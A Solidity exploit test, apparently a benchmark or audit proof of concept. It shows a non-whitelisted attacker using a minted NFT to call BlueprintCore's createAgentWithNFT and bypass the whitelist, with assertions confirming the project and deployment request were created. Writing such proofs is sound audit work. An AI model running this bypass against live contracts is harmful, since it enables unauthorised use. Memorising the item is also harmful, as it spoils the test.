// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_576_L03_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        address attacker = address(0xB0B);
        uint256 tokenId = 1;
        bytes32 attackerProjectId = keccak256("attacker-project-whitelist-bypass");
        string memory base64Proposal = "base64Proposal";
        string memory serverURL = "app.crestal.network";

        _attacker(attacker);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        nft.mint(attacker, tokenId);
        assertFalse(blueprint.isWhitelistUser(attacker), "attacker unexpectedly whitelisted");

        bytes memory data = abi.encodeCall(
            BlueprintCore.createAgentWithNFT,
            (attackerProjectId, base64Proposal, address(0), serverURL, tokenId)
        );

        bool ok = _bypass("nonWhitelistedCreatesAgent", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        assertEq(blueprint.getLatestUserProjectID(attacker), attackerProjectId, "project not created");
        assertTrue(blueprint.getLatestDeploymentRequestID(attacker) != bytes32(0), "no deployment request");
        assertEq(uint8(blueprint.nftTokenIdMap(tokenId)), 2, "NFT not marked Pickup");
        assertFalse(blueprint.isWhitelistUser(attacker), "attacker became whitelisted");
    }
}
